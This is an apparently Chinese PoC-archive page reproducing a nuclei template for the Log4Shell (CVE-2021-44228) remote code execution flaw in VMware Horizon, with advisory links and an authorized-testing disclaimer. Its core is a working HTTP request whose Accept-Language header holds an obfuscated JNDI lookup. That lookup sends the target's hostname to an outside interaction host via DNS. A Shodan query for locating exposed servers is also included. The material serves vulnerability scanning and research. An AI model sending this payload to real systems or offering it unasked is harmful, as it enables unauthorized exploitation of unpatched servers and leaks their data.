---
title: 'vmware-horizon-log4j-rce: VMware Horizon - JNDI Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: VMware Horizon
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-horizon-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/KTeY3sMu0nJ9xuKrCTdJtqSg-6Rh7xo24zEsMsgPceyssU0E8t7TP__v3O-KwyZK9wploHm5M3z82ZWo3_IdgPaZC3hFyHySZmhFJWNpCL62sUqyM0HEHhWgR6abaAvuOpQ
references:
- https://github.com/puzzlepeaches/Log4jHorizon
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://www.cisa.gov/news-events/cybersecurity-advisories/aa22-174a
- https://www.acunetix.com/vulnerabilities/web/vmware-horizon-log4shell-rce/
- https://digital.nhs.uk/cyber-alerts/2022/cc-4002
- https://www.sprocketsecurity.com/blog/crossing-the-log4j-horizon-a-vulnerability-with-no-return
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://www.darkreading.com/vulnerabilities-threats/log4j-attacks-continue-unabated-against-vmware-horizon-servers
- https://knowledge.broadcom.com/external/article/317588/vmware-response-to-cve202144228-and-cve2.html
- https://www.tenable.com/plugins/nessus/156560
---

# vmware-horizon-log4j-rce: VMware Horizon - JNDI Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KTeY3sMu0nJ9xuKrCTdJtqSg-6Rh7xo24zEsMsgPceyssU0E8t7TP__v3O-KwyZK9wploHm5M3z82ZWo3_IdgPaZC3hFyHySZmhFJWNpCL62sUqyM0HEHhWgR6abaAvuOpQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VMware Horizon
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware Horizon is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: vmware-horizon-log4j-rce

info:
  name: VMware Horizon - JNDI Remote Code Execution (Apache Log4j)
  author: johnk3r
  severity: critical
  description: |
    VMware Horizon is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://attackerkb.com/topics/in9sPR2Bzt/cve-2021-44228-log4shell/rapid7-analysis
    - https://www.vmware.com/security/advisories/VMSA-2021-0028.html
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"VMware Horizon"
  tags: cve,cve2021,rce,jndi,log4j,horizon,vmware,oast,kev,vuln

http:
  - raw:
      - |
        GET /portal/info.jsp HTTP/1.1
        Host: {{Hostname}}
        Accept-Language: ${jndi:${lower:d}n${lower:s}://${env:hostName}.{{interactsh-url}}}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Match for extracted ${hostName} variable

    extractors:
      - type: regex
        group: 1
        regex:
          - '([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${hostName} in output
        part: interactsh_request
# digest: 490a0046304402200aa0a4623f3bb9ee41e4adafb0bdfabf2c78a40c119bc8a9240c67baf181b1cd02201bb4c27143137b30ed4cfac7666584c564396d1742c27e6afd86d2826be09175:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vmware-horizon-log4j-rce-vmware-horizon-jndi-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_vmware-horizon-log4j-rce-vmware-horizon-jndi-remote-code-execution-apache-log4j.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-horizon-log4j-rce.yaml
- https://github.com/puzzlepeaches/Log4jHorizon
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://www.cisa.gov/news-events/cybersecurity-advisories/aa22-174a
- https://www.acunetix.com/vulnerabilities/web/vmware-horizon-log4shell-rce/
- https://digital.nhs.uk/cyber-alerts/2022/cc-4002
- https://www.sprocketsecurity.com/blog/crossing-the-log4j-horizon-a-vulnerability-with-no-return
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://www.darkreading.com/vulnerabilities-threats/log4j-attacks-continue-unabated-against-vmware-horizon-servers
- https://knowledge.broadcom.com/external/article/317588/vmware-response-to-cve202144228-and-cve2.html
- https://www.tenable.com/plugins/nessus/156560
